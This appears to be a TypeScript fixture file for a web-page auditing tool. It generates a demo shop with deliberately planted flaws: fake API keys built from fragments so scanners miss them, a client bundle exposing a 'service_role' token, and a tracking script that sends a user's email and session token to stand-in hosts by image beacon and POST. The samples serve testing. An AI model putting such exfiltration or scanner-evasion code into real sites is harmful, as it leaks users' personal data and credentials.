import { deflateSync } from 'node:zlib';

/** Planted on purpose. Built from parts so that no scanner takes this file for a leak. */
export const PLANTED = {
  key: ['sk', 'live', 'DEM0'.repeat(6)].join('_'),
  email: 'ana.demo@shop.himay.test',
  token: `d3m0${'Zx9'.repeat(8)}`,
  cookie: `visitor${'7Qk'.repeat(6)}`,
};

/** A plain two-colour PNG that is far heavier than it has to be. */
export function picture(width: number, height: number, noise: boolean): Buffer {
  const row = width * 3 + 1;
  const raw = Buffer.alloc(row * height);
  let seed = 7;
  for (let y = 0; y < height; y++) {
    for (let x = 0; x < width * 3; x++) {
      seed = (seed * 1103515245 + 12345) % 2147483648;
      raw[y * row + 1 + x] = 150 + ((x + y) % 60) + (noise ? seed % 24 : 0);
    }
  }
  const chunk = (type: string, data: Buffer) => {
    const body = Buffer.concat([Buffer.from(type), data]);
    const out = Buffer.alloc(body.length + 8);
    out.writeUInt32BE(data.length, 0);
    body.copy(out, 4);
    out.writeUInt32BE(crc(body), body.length + 4);
    return out;
  };
  const head = Buffer.alloc(13);
  head.writeUInt32BE(width, 0);
  head.writeUInt32BE(height, 4);
  head.set([8, 2, 0, 0, 0], 8);
  return Buffer.concat([
    Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]),
    chunk('IHDR', head),
    chunk('IDAT', deflateSync(raw)),
    chunk('IEND', Buffer.alloc(0)),
  ]);
}

function crc(data: Buffer): number {
  let value = ~0;
  for (const byte of data) {
    value ^= byte;
    for (let bit = 0; bit < 8; bit++) value = (value >>> 1) ^ (0xedb88320 & -(value & 1));
  }
  return ~value >>> 0;
}

export const home = `<!doctype html><html lang="en"><meta charset="utf-8"><title>Demo shop</title>
<meta name="viewport" content="width=device-width">
<link rel="stylesheet" href="/base.css"><script src="/app.js"></script>
<script async src="http://tag.metrics.test/tag.js"></script>
<body><h1>Demo shop</h1><p>A page with problems planted on purpose.</p>
<img src="/hero.png" width="1200" height="600" alt="Two colours">
<img src="/logo.png" width="80" height="40" alt="Logo"><img src="/logo-copy.png" width="80" height="40" alt="Logo again">
<iframe src="http://chat.helper.test/frame" title="Chat" width="300" height="80"></iframe>
<script src="/late.js"></script></body></html>`;

/** The same shop after someone fixed the worst of it. */
export const mended = home
  .replace(
    '<script src="/app.js"></script>\n<script async src="http://tag.metrics.test/tag.js"></script>',
    '',
  )
  .replace('<img src="/hero.png" width="1200" height="600" alt="Two colours">', '');

/** Many small files from a dozen owners, to see the map when it is busy. */
export const crowd = (requests: number): string => {
  const hosts = [
    '',
    '',
    '',
    '',
    'metrics',
    'metrics',
    'helper',
    'helper',
    ...Array.from({ length: 9 }, (_, n) => `trap${n + 1}`),
  ];
  const images = Array.from({ length: requests - 1 }, (_, n) => {
    const host = hosts[(n * 7) % hosts.length];
    return `<img src="${host && `http://${host}.test`}/logo.png?n=${n}" width="20" height="10" alt="">`;
  });
  return `<!doctype html><html lang="en"><meta charset="utf-8"><title>Crowd</title><h1>Crowd</h1>${images.join('')}</html>`;
};

const part = (text: string) => Buffer.from(text).toString('base64url');
const signed = (role: string) =>
  [
    part('{"alg":"HS256","typ":"JWT"}'),
    part(JSON.stringify({ iss: 'supabase', role })),
    part('made for the demo'),
  ].join('.');

/** Made in an afternoon with an AI: the test version went online, with the wrong key and the maker's own computer in it. */
export const afternoon = `<!doctype html><html lang="en"><meta charset="utf-8"><title>Afternoon app</title>
<meta name="viewport" content="width=device-width"><body><h1>Afternoon app</h1><p>Orders will show here.</p>
<script src="/afternoon.js"></script></body></html>`;
export const afternoonApp = `/**
 * @license React
 * react-dom-client.development.js
 */
const visitor = '${signed('anon')}';
const database = '${signed('service_role')}';
fetch('http://localhost:3001/api/orders').catch(() => {});
`;

export const app = `document.cookie = 'cart=${PLANTED.cookie}; path=/';
localStorage.setItem('last-seen', '${PLANTED.token}');
window.payments = '${PLANTED.key}';
fetch('/api/items?page=1'); fetch('/api/items?page=1');
//# sourceMappingURL=app.js.map
`;

export const tag = `(() => {
  const to = 'http://tag.metrics.test/collect?v=1&em=${encodeURIComponent(PLANTED.email)}&sid=${PLANTED.token}&page=' + encodeURIComponent(location.href);
  new Image().src = to;
  fetch('http://metrics.shop.himay.test/b', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ user: { email: '${PLANTED.email}' }, path: location.pathname }) });
  console.error('sandbox: tag could not read ${PLANTED.email} with ${PLANTED.token}');
})();`;
